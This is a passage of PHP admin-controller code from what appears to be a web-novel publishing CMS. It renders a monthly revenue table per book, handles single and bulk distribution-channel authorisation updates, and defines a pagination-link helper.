			$authorName=htmlspecialchars((string)($xx['nickname']?$xx['nickname']:$xx['username']),ENT_QUOTES,'UTF-8');
			if($channelEnabled){
				if($qdNull){
					$qdInput='<input type="text" name="qd['.$bookId.']" value="" class="layui-input gf-qd-input" placeholder="待填写" maxlength="20">';
					$qdStatus='<span class="gf-tag gf-tag--pending">待填写</span>';
				}else{
					$qdInput='<input type="text" name="qd['.$bookId.']" value="'.gf_monthly_fen_text($xx['qd_fen']).'" class="layui-input gf-qd-input" maxlength="20">';
					$qdStatus='<span class="gf-tag gf-tag--done">已填写</span>';
				}
			}else{
				$qdInput='<span class="gf-muted">未授权</span>';
				$qdStatus='<span class="gf-tag gf-tag--none">无渠道</span>';
			}
			$dyManual=intval($xx['dy_manual'])===1?'<span class="gf-tag gf-tag--manual">人工</span>':'';
			$list.='<tr>
				<td>'.$bookId.'</td>
				<td>'.$bookTitle.'</td>
				<td>'.$authorName.'<br><span class="gf-muted">UID '.intval($xx['author_uid']).'</span></td>
				<td>'.number_format(floatval($xx['gross_rmb']),2,'.','').'</td>
				<td>'.gf_monthly_fen_text($xx['dy_calculated_fen']).'</td>
				<td>'.gf_monthly_fen_text($xx['dy_fen']).' '.$dyManual.'</td>
				<td>'.$qdInput.'</td>
				<td>'.$qdStatus.'</td>
				<td>'.$xx['update_time'].'</td>
				<td><a href="?p=/Sort/gf/id/'.$bookId.'&act=auto&period='.$period.'" class="layui-btn layui-btn-xs">明细</a></td>
			</tr>';
		}
		$this->assign('period',$period);
		$this->assign('only',$only);
		$this->assign('view',array('only_pending'=>$only==='pending'?1:0));
		if($list===''){
			$list='<tr><td colspan="10" style="text-align:center;color:#999;">该月份暂无统计记录，请先在作品页执行“重新统计”。</td></tr>';
		}
		$this->assign('list',$list);
		$this->assign('count_all',$countAll);
		$this->assign('count_rows',$totalRows);
		$this->assign('total_dy',gf_monthly_fen_text($totalDy));
		$this->assign('total_gross',number_format($totalGross,2,'.',''));
		$this->assign('total_qd',gf_monthly_fen_text($totalQd));
		$this->assign('pending_qd',$pendingQd);
		$this->assign('filled_qd',$filledQd);
		$this->assign('no_channel',$noChannel);
		$this->display('system/gfmonthlist.html');
	}

	public function sq(){
		global $dsql,$sq_xxx;
		$sql='';
		$sq__='';
		if(!$sq_xxx){
			$x='未设置渠道！';
			$url='?p=/Sort/index';
			error($x,$url,3);
		}
		$id=get('id','int');
		if(!$id){
			error('传递的参数值错误！',-1);
    	}
        if($_POST){
        	$arr=explode(',',$sq_xxx);
        	foreach($arr as $xx){
	    		$arr_=explode('-',$xx);
	    		$id_=$arr_[0];
	    		$name_=$arr_[1];
	    		$sq_='sq_'.$id_;
	    		$x=sort_safe_gpvar($sq_);
	    		if(!$x){
	    			$x=0;
	    		}else{
	    			$x=1;
	    		}
	    		$sql.=$sq_.'='.$x.',';
        	}
        	$sql=trim($sql,',');
			$auditChanged=$dsql->amd("update ay_content set $sql where id=$id limit 1");
			if ($auditChanged) sh_admin_desk_receipt($dsql, 'distribution.replaced', $id);
	     	$backurl=sh_site_notice_target(sort_safe_gpvar('backurl'));
            if(!$backurl){
            	$backurl='?p=/Sort/index';
            }
			success('修改成功！',$backurl);
        }
		$dbarr=$dsql->one("select * from ay_content where id=$id limit 1",1);
		if(!is_array($dbarr) || empty($dbarr)){
			error('作品不存在或已删除！',-1);
		}
     	$arr=explode(',',$sq_xxx);
    	foreach($arr as $xx){
    		$arr_=explode('-',$xx);
    		$id_=$arr_[0];
    		$name_=$arr_[1];
    		$sq_='sq_'.$id_;
    		$o=$dsql->one("SHOW FIELDS FROM ay_content where Field ='$sq_'",1);
    		if(!$o){
    			$dsql->amd("ALTER TABLE `ay_content` ADD `$sq_` TINYINT(1) NOT NULL DEFAULT '0', ADD INDEX `$sq_` (`$sq_`);");
    		}
		$x=$dbarr[$sq_] ?? 0;
    		if($x==1){
    			$ch=' checked';
    		}else{
    			$ch='';
    		}
    		$sq__.='<input type="checkbox" name="'.$sq_.'" value="1" title="'.$name_.'"'.$ch.'>';
    	}
        $this->assign('sq__',$sq__);
		$this->assign('dbarr',$dbarr);
		$this->display('system/sortsq.html');
    }
	public function duo(){
		global $dsql,$sq_xxx;
		$sql='';
		$sq__='';
		$idxxx='';
		if(!$sq_xxx){
			$x='未设置渠道！';
			$url='?p=/Sort/index';
			error($x,$url,3);
		}
        if($_POST){
        	$duo=sort_safe_gpvar('duo');
        	$status=sort_safe_gpvar('status');
        	if(!$duo){
				$x='请输入书籍ID！';
				$url='?p=/Sort/duo';
				error($x,$url,3);
        	}
        	$arr=explode(',',$sq_xxx);
        	foreach($arr as $xx){
	    		$arr_=explode('-',$xx);
	    		$id_=$arr_[0];
	    		$name_=$arr_[1];
	    		$sq_='sq_'.$id_;
	    		$x=sort_safe_gpvar($sq_);
	    		if(!$x){
	    			$x=0;
	    			continue;
	    		}else{
	    			$x=1;
	    		}
	    		if($status==1){
	    			$x=1;
	    		}else{
	    			$x=0;
	    		}
	    		$sql.=$sq_.'='.$x.',';
			}
			$sql=trim($sql,',');
			if($sql!==''){
				$receipts=[];
				$duo=str_replace('，',',',$duo);
				$arr=explode(',',$duo);
				foreach($arr as $xx){
					$xx=trim($xx);
					if(!ctype_digit($xx) || (int)$xx<=0){
						continue;
					}
					$xx=(int)$xx;
					$auditChanged=$dsql->amd("update ay_content set $sql where id=$xx limit 1");
					if ($auditChanged) $receipts[]=$xx;
				}
				sh_admin_desk_receipt($dsql, $status==1 ? 'distribution.granted' : 'distribution.revoked', $receipts);
			}
        	$backurl='?p=/Sort/index';
			success('修改成功！',$backurl);
		}else{
		 	$query=(string)($_SERVER['QUERY_STRING'] ?? '');
	 	 	if (preg_match('~(?:^|/)duo/([^/&]+)~', $query, $match)) {
		 		$idxxx=str_replace('-',',',$match[1]);
		 	}
        }
    	$arr=explode(',',$sq_xxx);
    	foreach($arr as $xx){
    		$arr_=explode('-',$xx);
    		$id_=$arr_[0];
    		$name_=$arr_[1];
    		$sq_='sq_'.$id_;
    		$o=$dsql->one("SHOW FIELDS FROM ay_content where Field ='$sq_'",1);
    		if(!$o){
    			$dsql->amd("ALTER TABLE `ay_content` ADD `$sq_` TINYINT(1) NOT NULL DEFAULT '0', ADD INDEX `$sq_` (`$sq_`);");
    		}
    		$sq__.='<input type="checkbox" name="'.$sq_.'" value="1" title="'.$name_.'">';
    	}
        $this->assign('sq__',$sq__);
        $this->assign('idxxx',$idxxx);
		$this->display('system/sortduo.html');
    }
}
function pagebox($pageurl,$total,$pagenum,$page,$prepg,$nextpg){
	$numnav='';
	!$pagenum?$prepg='':'';
	if($prepg){
		$x=str_replace('&page=','',$pageurl);
		if($prepg==1){
			$xurl=$x;
		}else{
			$xurl=$pageurl.$prepg;
		}
		$pre='<a href="'.$xurl.'">前一页</a>';
		$first='<a href="'.$x.'">首页</a>';
	}else{
		$pre='<a class="no">前一页</a>';
		$first='<a class="no">首页</a>';
	}
	if($nextpg){
		$next='<a href="'.$pageurl.$nextpg.'">后一页</a>';
		$last='<a href="'.$pageurl.$pagenum.'">尾页</a>';
	}else{
		$next='<a class="no">后一页</a>';
		$last='<a class="no">尾页</a>';
	}
	if($pagenum=='1'){
		$numnav='<a class="page-num page-num-current">1</a>';
	}else if($pagenum>1){
		if($page<3){
			for($i=1;$i<=(($pagenum>=3)?3:$pagenum);$i++){
				if($page==$i){
					$numnav.='<a class="page-num page-num-current">'.$i.'</a>';
				}else{
					$x=str_replace('&page=','',$pageurl);
					if($i!=1){
						$x=$pageurl.$i;
					}
					$numnav.='<a class="page-num" href="'.$x.'">'.$i.'</a>';
				}
			}
		}else{
			for($i=($page-1);$i<=((($page+1)<=$pagenum)?($page+1):$pagenum);$i++){
				if($page==$i){
					$numnav.='<a class="page-num page-num-current">'.$i.'</a>';
				}else{
					$numnav.='<a class="page-num" href="'.$pageurl.$i.'">'.$i.'</a>';
				}
			}
		}
		$numnav.='<a class="page-num">...</a>';
		if($page!=$pagenum && $page!=($pagenum-1)){
			(($page+5)<=$pagenum)?$page_big=($page+5):$page_big=$pagenum;
			$numnav.='<a class="page-num" href="'.$pageurl.$page_big.'">'.$page_big.'</a>';
		}
	}
	$xxx='
    <span class="page-status">共'.$total.'条 当前'.$page.'/'.$pagenum.'页</span>
    <span class="page-index">'.$first.'</span>
    <span class="page-pre">'.$pre.'</span>
    <span class="page-numbar">'.$numnav.'</span>
    <span class="page-next">'.$next.'</span>
    <span class="page-last">'.$last.'</span>';
	return $xxx;
}
